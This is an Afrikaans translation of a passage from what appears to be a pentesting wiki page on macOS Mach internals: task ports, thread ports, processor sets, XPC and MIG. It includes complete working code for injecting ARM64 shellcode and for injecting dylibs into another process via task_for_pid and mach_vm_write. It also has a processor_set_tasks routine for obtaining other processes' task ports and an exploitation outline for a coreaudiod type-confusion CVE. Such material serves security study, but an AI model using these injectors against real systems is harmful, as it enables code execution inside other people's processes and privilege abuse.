Mach het oorspronklik nie "prosesse" gehad nie; dit het "take" gehad, wat meer as houers vir drade beskou is. Toe Mach met BSD saamgevoeg is, is **elke taak met ’n BSD-proses geassosieer**. Elke BSD-proses het dus die besonderhede wat dit nodig het om ’n proses te wees, en elke Mach-taak het ook sy eie interne werking (behalwe vir die niebestaande pid 0, wat die `kernel_task` is).

Daar is twee baie interessante funksies wat hiermee verband hou:<sup>[[7]](#references)</sup>

- `task_for_pid(target_task_port, pid, &task_port_of_pid)`: Verkry ’n SEND-reg vir die taakpoort van die taak wat deur die `pid` gespesifiseer word, en gee dit aan die aangeduide `target_task_port` (wat gewoonlik die aanroepende taak is wat `mach_task_self()` gebruik het, maar wat ook ’n SEND-poort oor ’n ander taak kan wees.)
- `pid_for_task(task, &pid)`: Bepaal, gegewe ’n SEND-reg op ’n taak, met watter PID die taak geassosieer word.

Om handelinge binne die taak uit te voer, het die taak ’n `SEND`-reg op homself nodig deur `mach_task_self()` aan te roep (wat die `task_self_trap` (28) gebruik). Met hierdie toestemming kan ’n taak verskeie handelinge uitvoer, soos:

- `task_threads`: Verkry SEND-regte op al die taakpoorte van die taak se drade
- `task_info`: Verkry inligting oor ’n taak
- `task_suspend/resume`: Onderbreek of hervat ’n taak
- `task_[get/set]_special_port`
- `thread_create`: Skep ’n draad
- `task_[get/set]_state`: Beheer die taak se toestand
- en meer kan in [**mach/task.h**](https://github.com/phracker/MacOSX-SDKs/blob/master/MacOSX11.3.sdk/System/Library/Frameworks/Kernel.framework/Versions/A/Headers/mach/task.h) gevind word

> [!CAUTION]
> Let daarop dat dit met ’n SEND-reg op die taakpoort van ’n **ander taak** moontlik is om sulke handelinge op daardie ander taak uit te voer.

Boonop is die taakpoort ook die **`vm_map`**-poort, wat ’n aanroeper toelaat om **geheue te lees en te manipuleer** binne ’n taak met funksies soos `vm_read()` en `vm_write()`. Dit beteken dat ’n taak met SEND-regte op ’n ander taak se taakpoort **kode in daardie taak kan inspuit**.

Onthou dat die **kern ook ’n taak is**; as iemand dus daarin slaag om **SEND-toestemmings** op die **`kernel_task`** te verkry, sal daardie persoon die kern enigiets kan laat uitvoer (jailbreaks).

- Roep `mach_task_self()` aan om **die naam** van hierdie poort vir die aanroepende taak te verkry. Hierdie poort word slegs oor **`exec()`** **geërf**; ’n nuwe taak wat met `fork()` geskep word, kry ’n nuwe taakpoort (as ’n spesiale geval kry ’n taak ook ’n nuwe taakpoort ná `exec()`in ’n suid-binêre lêer). Die enigste manier om ’n taak te skep en sy poort te verkry, is om die ["port swap dance"](https://robert.sesek.com/2014/1/changes_to_xnu_mach_ipc.html) uit te voer terwyl ’n `fork()` gedoen word.
- Dit is die beperkings op toegang tot die poort (uit `macos_task_policy` van die binêre lêer `AppleMobileFileIntegrity`):
  - As die toepassing die **`com.apple.security.get-task-allow` entitlement** het, kan prosesse van **dieselfde gebruiker toegang tot die taakpoort verkry** (word algemeen deur Xcode vir ontfouting bygevoeg). Die **notarization**-proses sal dit nie vir produksievrystellings toelaat nie.
  - Toepassings met die **`com.apple.system-task-ports`**-entitlement kan die **taakpoort van enige** proses verkry, behalwe dié van die kern. In ouer weergawes is dit **`task_for_pid-allow`** genoem. Dit word slegs aan Apple-toepassings toegestaan.
  - **Root kan toegang tot taakpoorte verkry** van toepassings wat **nie** met ’n **hardened** runtime gekompileer is nie (en nie van Apple afkomstig is nie).

**Die taaknaam-poort:** ’n Onbevoorregte weergawe van die _taakpoort_. Dit verwys na die taak, maar laat nie toe dat dit beheer word nie. Die enigste ding wat blykbaar daardeur beskikbaar is, is `task_info()`.

### <span class="translation-source-anchor" id="thread-poorte"></span><span class="translation-source-anchor" id="thread-ports"></span>Draadpoorte

Drade het ook geassosieerde poorte, wat sigbaar is vanuit die taak deur **`task_threads`** aan te roep en vanuit die verwerker met `processor_set_threads`. ’n SEND-reg op die draadpoort laat die gebruik van funksies uit die `thread_act`-substelsel toe, soos:

- `thread_terminate`
- `thread_[get/set]_state`
- `act_[get/set]_state`
- `thread_[suspend/resume]`
- `thread_info`
- ...

Enige draad kan hierdie poort verkry deur **`mach_thread_sef`** aan te roep.

### <span class="translation-source-anchor" id="shellcode-injection-in-thread-via-task-poort"></span><span class="translation-source-anchor" id="shellcode-injection-in-thread-via-task-port"></span>Shellcode-inspuiting in ’n draad via ’n taakpoort

Jy kan ’n shellcode verkry van:


{{#ref}}
../../macos-apps-inspecting-debugging-and-fuzzing/arm64-basic-assembly.md
{{#endref}}

{{#tabs}}
{{#tab name="mysleep.m"}}

```objectivec
// clang -framework Foundation mysleep.m -o mysleep
// codesign --entitlements entitlements.plist -s - mysleep

#import <Foundation/Foundation.h>

double performMathOperations() {
    double result = 0;
    for (int i = 0; i < 10000; i++) {
        result += sqrt(i) * tan(i) - cos(i);
    }
    return result;
}

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        NSLog(@"Process ID: %d", [[NSProcessInfo processInfo]
processIdentifier]);
        while (true) {
            [NSThread sleepForTimeInterval:5];

            performMathOperations();  // Silent action

            [NSThread sleepForTimeInterval:5];
        }
    }
    return 0;
}
```

{{#endtab}}

{{#tab name="entitlements.plist"}}

```xml
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.get-task-allow</key>
    <true/>
</dict>
</plist>
```

{{#endtab}}
{{#endtabs}}

**Kompileer** die vorige program en voeg die **entitlements** by om kode as dieselfde gebruiker te kan inspuit (anders sal jy **sudo** moet gebruik).<sup>[[3]](#references)</sup>

<details>

<summary>sc_injector.m</summary>

```objectivec
// gcc -framework Foundation -framework Appkit sc_injector.m -o sc_injector
// Based on https://gist.github.com/knightsc/45edfc4903a9d2fa9f5905f60b02ce5a?permalink_comment_id=2981669
// and on https://newosxbook.com/src.jl?tree=listings&file=inject.c


#import <Foundation/Foundation.h>
#import <AppKit/AppKit.h>
#include <mach/mach_vm.h>
#include <sys/sysctl.h>


#ifdef __arm64__

kern_return_t mach_vm_allocate
(
        vm_map_t target,
        mach_vm_address_t *address,
        mach_vm_size_t size,
        int flags
);

kern_return_t mach_vm_write
(
        vm_map_t target_task,
        mach_vm_address_t address,
        vm_offset_t data,
        mach_msg_type_number_t dataCnt
);


#else
#include <mach/mach_vm.h>
#endif


#define STACK_SIZE 65536
#define CODE_SIZE 128

// ARM64 shellcode that executes touch /tmp/lalala
char injectedCode[] = "\xff\x03\x01\xd1\xe1\x03\x00\x91\x60\x01\x00\x10\x20\x00\x00\xf9\x60\x01\x00\x10\x20\x04\x00\xf9\x40\x01\x00\x10\x20\x08\x00\xf9\x3f\x0c\x00\xf9\x80\x00\x00\x10\xe2\x03\x1f\xaa\x70\x07\x80\xd2\x01\x00\x00\xd4\x2f\x62\x69\x6e\x2f\x73\x68\x00\x2d\x63\x00\x00\x74\x6f\x75\x63\x68\x20\x2f\x74\x6d\x70\x2f\x6c\x61\x6c\x61\x6c\x61\x00";


int inject(pid_t pid){

    task_t remoteTask;

    // Get access to the task port of the process we want to inject into
    kern_return_t kr = task_for_pid(mach_task_self(), pid, &remoteTask);
    if (kr != KERN_SUCCESS) {
        fprintf (stderr, "Unable to call task_for_pid on pid %d: %d. Cannot continue!\n",pid, kr);
        return (-1);
    }
    else{
        printf("Gathered privileges over the task port of process: %d\n", pid);
    }

    // Allocate memory for the stack
    mach_vm_address_t remoteStack64 = (vm_address_t) NULL;
    mach_vm_address_t remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate(remoteTask, &remoteStack64, STACK_SIZE, VM_FLAGS_ANYWHERE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote stack in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }
    else
    {

        fprintf (stderr, "Allocated remote stack @0x%llx\n", remoteStack64);
    }

    // Allocate memory for the code
    remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate( remoteTask, &remoteCode64, CODE_SIZE, VM_FLAGS_ANYWHERE );

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote code in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }


    // Write the shellcode to the allocated memory
    kr = mach_vm_write(remoteTask,                   // Task port
	                   remoteCode64,                 // Virtual Address (Destination)
	                   (vm_address_t) injectedCode,  // Source
	                    0xa9);                       // Length of the source


    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to write remote thread memory: Error %s\n", mach_error_string(kr));
	return (-3);
    }


    // Set the permissions on the allocated code memory
    kr  = vm_protect(remoteTask, remoteCode64, 0x70, FALSE, VM_PROT_READ | VM_PROT_EXECUTE);

    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to set memory permissions for remote thread's code: Error %s\n", mach_error_string(kr));
	return (-4);
    }

    // Set the permissions on the allocated stack memory
    kr  = vm_protect(remoteTask, remoteStack64, STACK_SIZE, TRUE, VM_PROT_READ | VM_PROT_WRITE);

    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to set memory permissions for remote thread's stack: Error %s\n", mach_error_string(kr));
	return (-4);
    }

    // Create thread to run shellcode
    struct arm_unified_thread_state remoteThreadState64;
    thread_act_t         remoteThread;

    memset(&remoteThreadState64, '\0', sizeof(remoteThreadState64) );

    remoteStack64 += (STACK_SIZE / 2); // this is the real stack
        //remoteStack64 -= 8;  // need alignment of 16

    const char* p = (const char*) remoteCode64;

    remoteThreadState64.ash.flavor = ARM_THREAD_STATE64;
    remoteThreadState64.ash.count = ARM_THREAD_STATE64_COUNT;
    remoteThreadState64.ts_64.__pc = (u_int64_t) remoteCode64;
    remoteThreadState64.ts_64.__sp = (u_int64_t) remoteStack64;

    printf ("Remote Stack 64  0x%llx, Remote code is %p\n", remoteStack64, p );

    kr = thread_create_running(remoteTask, ARM_THREAD_STATE64, // ARM_THREAD_STATE64,
    (thread_state_t) &remoteThreadState64.ts_64, ARM_THREAD_STATE64_COUNT , &remoteThread );

    if (kr != KERN_SUCCESS) {
        fprintf(stderr,"Unable to create remote thread: error %s", mach_error_string (kr));
        return (-3);
    }

    return (0);
}

pid_t pidForProcessName(NSString *processName) {
    NSArray *arguments = @[@"pgrep", processName];
    NSTask *task = [[NSTask alloc] init];
    [task setLaunchPath:@"/usr/bin/env"];
    [task setArguments:arguments];

    NSPipe *pipe = [NSPipe pipe];
    [task setStandardOutput:pipe];

    NSFileHandle *file = [pipe fileHandleForReading];

    [task launch];

    NSData *data = [file readDataToEndOfFile];
    NSString *string = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];

    return (pid_t)[string integerValue];
}

BOOL isStringNumeric(NSString *str) {
    NSCharacterSet* nonNumbers = [[NSCharacterSet decimalDigitCharacterSet] invertedSet];
    NSRange r = [str rangeOfCharacterFromSet: nonNumbers];
    return r.location == NSNotFound;
}

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        if (argc < 2) {
            NSLog(@"Usage: %s <pid or process name>", argv[0]);
            return 1;
        }

        NSString *arg = [NSString stringWithUTF8String:argv[1]];
        pid_t pid;

        if (isStringNumeric(arg)) {
            pid = [arg intValue];
        } else {
            pid = pidForProcessName(arg);
            if (pid == 0) {
                NSLog(@"Error: Process named '%@' not found.", arg);
                return 1;
            }
            else{
                printf("Found PID of process '%s': %d\n", [arg UTF8String], pid);
            }
        }

        inject(pid);
    }

    return 0;
}
```

</details>

```bash
gcc -framework Foundation -framework Appkit sc_inject.m -o sc_inject
./inject <pi or string>
```

> [!TIP]
> Om dit op iOS te laat werk, het jy die entitlement `dynamic-codesigning` nodig sodat jy skryfbare geheue uitvoerbaar kan maak.

### <span class="translation-source-anchor" id="dylib-injection-in-thread-via-task-port"></span>Dylib-inspuiting in 'n thread via 'n Task-poort

In macOS kan **threads** via **Mach** of met behulp van die **posix `pthread` API** gemanipuleer word. Die thread wat ons in die vorige inspuiting geskep het, is met die Mach-API geskep en **voldoen dus nie aan posix nie**.

Dit was moontlik om **eenvoudige shellcode in te spuit** om 'n opdrag uit te voer omdat dit **nie met posix-voldoenende** API's hoef te werk nie, slegs met Mach. **Komplekser inspuitings** sou vereis dat die **thread** ook **aan posix voldoen**.

Om die **thread te verbeter**, moet dit dus **`pthread_create_from_mach_thread` aanroep**, wat **'n geldige pthread sal skep**. Hierdie nuwe pthread kan dan **dlopen aanroep** om **'n dylib te laai** vanaf die stelsel. In plaas daarvan om nuwe shellcode vir verskillende aksies te skryf, kan jy dus pasgemaakte biblioteke laai.<sup>[[2]](#references)</sup>

Jy kan **voorbeeld-dylibs** vind in (byvoorbeeld die een wat 'n log genereer waarna jy kan luister):


{{#ref}}
../macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md
{{#endref}}

<details>

<summary>dylib_injector.m</summary>

```objectivec
// gcc -framework Foundation -framework Appkit dylib_injector.m -o dylib_injector
// Based on http://newosxbook.com/src.jl?tree=listings&file=inject.c
#include <dlfcn.h>
#include <stdio.h>
#include <unistd.h>
#include <sys/types.h>
#include <mach/mach.h>
#include <mach/error.h>
#include <errno.h>
#include <stdlib.h>
#include <sys/sysctl.h>
#include <sys/mman.h>

#include <sys/stat.h>
#include <pthread.h>


#ifdef __arm64__
//#include "mach/arm/thread_status.h"

// Apple says: mach/mach_vm.h:1:2: error: mach_vm.h unsupported
// And I say, bullshit.
kern_return_t mach_vm_allocate
(
        vm_map_t target,
        mach_vm_address_t *address,
        mach_vm_size_t size,
        int flags
);

kern_return_t mach_vm_write
(
        vm_map_t target_task,
        mach_vm_address_t address,
        vm_offset_t data,
        mach_msg_type_number_t dataCnt
);


#else
#include <mach/mach_vm.h>
#endif


#define STACK_SIZE 65536
#define CODE_SIZE 128


char injectedCode[] =

    // "\x00\x00\x20\xd4" // BRK X0     ; // useful if you need a break :)

    // Call pthread_set_self

    "\xff\x83\x00\xd1" // SUB SP, SP, #0x20         ; Allocate 32 bytes of space on the stack for local variables
    "\xFD\x7B\x01\xA9" // STP X29, X30, [SP, #0x10] ; Save frame pointer and link register on the stack
    "\xFD\x43\x00\x91" // ADD X29, SP, #0x10        ; Set frame pointer to current stack pointer
    "\xff\x43\x00\xd1" // SUB SP, SP, #0x10         ; Space for the
    "\xE0\x03\x00\x91" // MOV X0, SP                ; (arg0)Store in the stack the thread struct
    "\x01\x00\x80\xd2" // MOVZ X1, 0                ; X1 (arg1) = 0;
    "\xA2\x00\x00\x10" // ADR X2, 0x14              ; (arg2)12bytes from here, Address where the new thread should start
    "\x03\x00\x80\xd2" // MOVZ X3, 0                ; X3 (arg3) = 0;
    "\x68\x01\x00\x58" // LDR X8, #44               ; load address of PTHRDCRT (pthread_create_from_mach_thread)
    "\x00\x01\x3f\xd6" // BLR X8                    ; call pthread_create_from_mach_thread
    "\x00\x00\x00\x14" // loop: b loop              ; loop forever

    // Call dlopen with the path to the library
    "\xC0\x01\x00\x10"  // ADR X0, #56  ; X0 => "LIBLIBLIB...";
    "\x68\x01\x00\x58"  // LDR X8, #44 ; load DLOPEN
    "\x01\x00\x80\xd2"  // MOVZ X1, 0 ; X1 = 0;
    "\x29\x01\x00\x91"  // ADD   x9, x9, 0  - I left this as a nop
    "\x00\x01\x3f\xd6"  // BLR X8     ; do dlopen()

    // Call pthread_exit
    "\xA8\x00\x00\x58"  // LDR X8, #20 ; load PTHREADEXT
    "\x00\x00\x80\xd2"  // MOVZ X0, 0 ; X1 = 0;
    "\x00\x01\x3f\xd6"  // BLR X8     ; do pthread_exit

    "PTHRDCRT"  // <-
    "PTHRDEXT"  // <-
    "DLOPEN__"  // <-
    "LIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIB"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" ;




int inject(pid_t pid, const char *lib) {

    task_t remoteTask;
    struct stat buf;

    // Check if the library exists
    int rc = stat (lib, &buf);

    if (rc != 0)
    {
        fprintf (stderr, "Unable to open library file %s (%s) - Cannot inject\n", lib,strerror (errno));
        //return (-9);
    }

    // Get access to the task port of the process we want to inject into
    kern_return_t kr = task_for_pid(mach_task_self(), pid, &remoteTask);
    if (kr != KERN_SUCCESS) {
        fprintf (stderr, "Unable to call task_for_pid on pid %d: %d. Cannot continue!\n",pid, kr);
        return (-1);
    }
    else{
        printf("Gathered privileges over the task port of process: %d\n", pid);
    }

    // Allocate memory for the stack
    mach_vm_address_t remoteStack64 = (vm_address_t) NULL;
    mach_vm_address_t remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate(remoteTask, &remoteStack64, STACK_SIZE, VM_FLAGS_ANYWHERE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote stack in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }
    else
    {

        fprintf (stderr, "Allocated remote stack @0x%llx\n", remoteStack64);
    }

    // Allocate memory for the code
    remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate( remoteTask, &remoteCode64, CODE_SIZE, VM_FLAGS_ANYWHERE );

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote code in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }


    // Patch shellcode

    int i = 0;
    char *possiblePatchLocation = (injectedCode );
    for (i = 0 ; i < 0x100; i++)
    {

        // Patching is crude, but works.
        //
        extern void *_pthread_set_self;
        possiblePatchLocation++;


        uint64_t addrOfPthreadCreate = dlsym ( RTLD_DEFAULT, "pthread_create_from_mach_thread"); //(uint64_t) pthread_create_from_mach_thread;
        uint64_t addrOfPthreadExit = dlsym (RTLD_DEFAULT, "pthread_exit"); //(uint64_t) pthread_exit;
        uint64_t addrOfDlopen = (uint64_t) dlopen;

        if (memcmp (possiblePatchLocation, "PTHRDEXT", 8) == 0)
        {
            memcpy(possiblePatchLocation, &addrOfPthreadExit,8);
            printf ("Pthread exit  @%llx, %llx\n", addrOfPthreadExit, pthread_exit);
        }

        if (memcmp (possiblePatchLocation, "PTHRDCRT", 8) == 0)
        {
            memcpy(possiblePatchLocation, &addrOfPthreadCreate,8);
            printf ("Pthread create from mach thread @%llx\n", addrOfPthreadCreate);
        }

        if (memcmp(possiblePatchLocation, "DLOPEN__", 6) == 0)
        {
            printf ("DLOpen @%llx\n", addrOfDlopen);
            memcpy(possiblePatchLocation, &addrOfDlopen, sizeof(uint64_t));
        }

        if (memcmp(possiblePatchLocation, "LIBLIBLIB", 9) == 0)
        {
            strcpy(possiblePatchLocation, lib );
        }
    }

	// Write the shellcode to the allocated memory
    kr = mach_vm_write(remoteTask,                   // Task port
	                   remoteCode64,                 // Virtual Address (Destination)
	                   (vm_address_t) injectedCode,  // Source
	                    0xa9);                       // Length of the source


    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to write remote thread memory: Error %s\n", mach_error_string(kr));
        return (-3);
    }


    // Set the permissions on the allocated code memory
    kr  = vm_protect(remoteTask, remoteCode64, 0x70, FALSE, VM_PROT_READ | VM_PROT_EXECUTE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to set memory permissions for remote thread's code: Error %s\n", mach_error_string(kr));
        return (-4);
    }

    // Set the permissions on the allocated stack memory
    kr  = vm_protect(remoteTask, remoteStack64, STACK_SIZE, TRUE, VM_PROT_READ | VM_PROT_WRITE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to set memory permissions for remote thread's stack: Error %s\n", mach_error_string(kr));
        return (-4);
    }


    // Create thread to run shellcode
    struct arm_unified_thread_state remoteThreadState64;
    thread_act_t         remoteThread;

    memset(&remoteThreadState64, '\0', sizeof(remoteThreadState64) );

    remoteStack64 += (STACK_SIZE / 2); // this is the real stack
        //remoteStack64 -= 8;  // need alignment of 16

    const char* p = (const char*) remoteCode64;

    remoteThreadState64.ash.flavor = ARM_THREAD_STATE64;
    remoteThreadState64.ash.count = ARM_THREAD_STATE64_COUNT;
    remoteThreadState64.ts_64.__pc = (u_int64_t) remoteCode64;
    remoteThreadState64.ts_64.__sp = (u_int64_t) remoteStack64;

    printf ("Remote Stack 64  0x%llx, Remote code is %p\n", remoteStack64, p );

    kr = thread_create_running(remoteTask, ARM_THREAD_STATE64, // ARM_THREAD_STATE64,
    (thread_state_t) &remoteThreadState64.ts_64, ARM_THREAD_STATE64_COUNT , &remoteThread );

    if (kr != KERN_SUCCESS) {
        fprintf(stderr,"Unable to create remote thread: error %s", mach_error_string (kr));
        return (-3);
    }

    return (0);
}



int main(int argc, const char * argv[])
{
    if (argc < 3)
	{
		fprintf (stderr, "Usage: %s _pid_ _action_\n", argv[0]);
		fprintf (stderr, "   _action_: path to a dylib on disk\n");
		exit(0);
	}

    pid_t pid = atoi(argv[1]);
    const char *action = argv[2];
    struct stat buf;

    int rc = stat (action, &buf);
    if (rc == 0) inject(pid,action);
    else
    {
        fprintf(stderr,"Dylib not found\n");
    }

}
```

</details>

```bash
gcc -framework Foundation -framework Appkit dylib_injector.m -o dylib_injector
./inject <pid-of-mysleep> </path/to/lib.dylib>
```

### <span class="translation-source-anchor" id="thread-hijacking-via-task-port"></span>Draadkaping via die taakpoort <a href="#step-1-thread-hijacking" id="step-1-thread-hijacking"></a>

Met hierdie tegniek word ’n draad van die proses gekaap:


{{#ref}}
macos-thread-injection-via-task-port.md
{{#endref}}

### <span class="translation-source-anchor" id="task-port-injection-detection"></span>Opsporing van inspuiting via die taakpoort

Wanneer `task_for_pid` of `thread_create_*` aangeroep word, verhoog die kernel ’n teller in die struct task. Dié teller kan vanuit gebruikersmodus verkry word deur task_info(task, TASK_EXTMOD_INFO, ...) aan te roep.

## <span class="translation-source-anchor" id="exception-ports"></span>Uitsonderingspoorte

Wanneer ’n uitsondering in ’n draad voorkom, word die uitsondering na die draad se aangewese uitsonderingspoort gestuur. As die draad dit nie hanteer nie, word dit na die taak se uitsonderingspoorte gestuur. As die taak dit nie hanteer nie, word dit na die gasheerpoort gestuur, wat deur launchd bestuur word (waar dit erken word). Dit word uitsonderingstriage genoem.

Let daarop dat die verslag gewoonlik uiteindelik deur die ReportCrash-daemon hanteer word as die uitsondering nie behoorlik hanteer word nie. Dit is egter moontlik vir ’n ander draad in dieselfde taak om die uitsondering te hanteer; dit is wat nutsmiddels vir omvalverslagdoening soos `PLCreashReporter` doen.

## <span class="translation-source-anchor" id="other-objects"></span>Ander objekte

### <span class="translation-source-anchor" id="clock"></span>Klok

Enige gebruiker kan inligting oor die klok bekom, maar om die tyd in te stel of ander instellings te verander, moet ’n mens root wees.

Om inligting te bekom, kan funksies uit die `clock`-substelsel aangeroep word, soos: `clock_get_time`, `clock_get_attributtes` of `clock_alarm`\
Om waardes te verander, kan die `clock_priv`-substelsel gebruik word met funksies soos `clock_set_time` en `clock_set_attributes`

### <span class="translation-source-anchor" id="processors-and-processor-set"></span>Verwerkers en verwerkerstel

Die verwerker-API’s maak dit moontlik om ’n enkele logiese verwerker te beheer deur funksies soos `processor_start`, `processor_exit`, `processor_info` en `processor_get_assignment`.

Verder bied die **verwerkerstel**-API’s ’n manier om verskeie verwerkers in ’n groep saam te voeg. Die verstekverwerkerstel kan verkry word deur **`processor_set_default`** aan te roep.\
Hier is ’n paar interessante API’s vir wisselwerking met die verwerkerstel:

- `processor_set_statistics`
- `processor_set_tasks`: Gee ’n skikking van stuurregte vir alle take in die verwerkerstel terug
- `processor_set_threads`: Gee ’n skikking van stuurregte vir alle drade in die verwerkerstel terug
- `processor_set_stack_usage`
- `processor_set_info`

Soos in [**hierdie plasing**](https://reverse.put.as/2014/05/05/about-the-processor_set_tasks-access-to-kernel-memory-vulnerability/) genoem word, het dit vroeër toegelaat dat die beskerming wat hierbo genoem is, omseil word om taakpoorte van ander prosesse te bekom en hulle te beheer deur **`processor_set_tasks`** aan te roep en ’n gasheerpoort op elke proses te verkry.<sup>[[10]](#references)</sup>\
Deesdae moet jy root wees om daardie funksie te gebruik, en dit is beskerm sodat jy hierdie poorte slegs op onbeskermde prosesse sal kan verkry.<sup>[[10]](#references)</sup>

Jy kan dit hiermee probeer:

<details>

<summary><strong>processor_set_tasks-kode</strong></summary>

````c
// Main part of the code from https://newosxbook.com/articles/PST2.html
//gcc ./port_pid.c -o port_pid

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/sysctl.h>
#include <libproc.h>
#include <mach/mach.h>
#include <errno.h>
#include <string.h>
#include <mach/exception_types.h>
#include <mach/mach_host.h>
#include <mach/host_priv.h>
#include <mach/processor_set.h>
#include <mach/mach_init.h>
#include <mach/mach_port.h>
#include <mach/vm_map.h>
#include <mach/task.h>
#include <mach/task_info.h>
#include <mach/mach_traps.h>
#include <mach/mach_error.h>
#include <mach/thread_act.h>
#include <mach/thread_info.h>
#include <mach-o/loader.h>
#include <mach-o/nlist.h>
#include <sys/ptrace.h>

mach_port_t task_for_pid_workaround(int Pid)
{

  host_t        myhost = mach_host_self(); // host self is host priv if you're root anyway..
  mach_port_t   psDefault;
  mach_port_t   psDefault_control;

  task_array_t  tasks;
  mach_msg_type_number_t numTasks;
  int i;

   thread_array_t       threads;
   thread_info_data_t   tInfo;

  kern_return_t kr;

  kr = processor_set_default(myhost, &psDefault);

  kr = host_processor_set_priv(myhost, psDefault, &psDefault_control);
 if (kr != KERN_SUCCESS) { fprintf(stderr, "host_processor_set_priv failed with error %x\n", kr);
         mach_error("host_processor_set_priv",kr); exit(1);}

  printf("So far so good\n");

  kr = processor_set_tasks(psDefault_control, &tasks, &numTasks);
  if (kr != KERN_SUCCESS) { fprintf(stderr,"processor_set_tasks failed with error %x\n",kr); exit(1); }

  for (i = 0; i < numTasks; i++)
        {
                int pid;
                pid_for_task(tasks[i], &pid);
                printf("TASK %d PID :%d\n", i,pid);
				char pathbuf[PROC_PIDPATHINFO_MAXSIZE];
				if (proc_pidpath(pid, pathbuf, sizeof(pathbuf)) > 0) {
					printf("Command line: %s\n", pathbuf);
				} else {
					printf("proc_pidpath failed: %s\n", strerror(errno));
				}
            if (pid == Pid){
                printf("Found\n");
                return (tasks[i]);
            }
        }

   return (MACH_PORT_NULL);
} // end workaround



int main(int argc, char *argv[]) {
    /*if (argc != 2) {
        fprintf(stderr, "Usage: %s <PID>\n", argv[0]);
        return 1;
    }

    pid_t pid = atoi(argv[1]);
    if (pid <= 0) {
        fprintf(stderr, "Invalid PID. Please enter a numeric value greater than 0.\n");
        return 1;
    }*/

    int pid = 1;

    task_for_pid_workaround(pid);
    return 0;
}

```
````

</details>

## XPC

### <span class="translation-source-anchor" id="basic-information-1"></span>Basiese inligting

XPC, wat staan vir XNU (die kern wat deur macOS gebruik word) interproseskommunikasie, is ’n raamwerk vir **kommunikasie tussen prosesse** op macOS en iOS. XPC bied ’n meganisme om **veilige, asinchrone metode-aanroepe tussen verskillende prosesse** op die stelsel te maak. Dit is deel van Apple se sekuriteitsbenadering en maak dit moontlik om **toepassings met geskeide voorregte te skep** waarin elke **komponent** met **slegs die toestemmings wat dit nodig het** werk om sy taak te verrig. Dit beperk die moontlike skade as ’n proses gekompromitteer word.

Vir meer inligting oor hoe hierdie **kommunikasie werk** en hoe dit **kwesbaar kan wees**, kyk na:


{{#ref}}
macos-xpc/
{{#endref}}

## MIG - Mach Interface Generator

MIG is geskep om die skryf van **Mach IPC**-kode te vereenvoudig. Dit is omdat baie van die werk om RPC te programmeer uit dieselfde handelinge bestaan (argumente verpak, die boodskap stuur, die data op die bediener uitpak...).

MIC **genereer basies die nodige kode** sodat ’n bediener en kliënt volgens ’n gegewe definisie (in IDL -Interface Definition Language-) kan kommunikeer. Selfs al is die gegenereerde kode onooglik, hoef ’n ontwikkelaar dit net in te voer, en sy kode sal baie eenvoudiger as voorheen wees.

Vir meer inligting, kyk na:


{{#ref}}
macos-mig-mach-interface-generator.md
{{#endref}}

## <span class="translation-source-anchor" id="mig-handler-type-confusion---fake-vtable-pointer-chain-hijack"></span>MIG-hanteerder se tipeverwarring -> vervalsde vtable-wyserkettingkaping

As ’n MIG-hanteerder **’n C++-objek herwin met ’n ID wat deur ’n Mach-boodskap verskaf is** (bv. uit ’n interne Object Map) en dan **’n spesifieke konkrete tipe aanneem sonder om die werklike dinamiese tipe te valideer**, kan latere virtuele aanroepe deur aanvallerbeheerde wysers uitgevoer word. In `coreaudiod` se `com.apple.audio.audiohald`-diens (CVE-2024-54529) het `_XIOContext_Fetch_Workgroup_Port` die opgesoekte `HALS_Object` as ’n `ioct` gebruik en ’n vtable-aanroep uitgevoer via:<sup>[[9]](#references)</sup>

```asm
mov rax, qword ptr [rdi]
call qword ptr [rax + 0x168]  ; indirect call through vtable slot
```

Omdat `rax` uit **veelvuldige dereferensies** voortspruit, vereis uitbuiting ’n gestruktureerde wyserketting eerder as ’n enkele oorskrywing. Een werkende uitleg:

1. Plaas in die **verwarde heap-objek** (wat as `ioct` behandel word) ’n **wyser by +0x68** na geheue onder die aanvaller se beheer.
2. Plaas by daardie beheerde geheue ’n **wyser by +0x0** na ’n **vervalste vtable**.
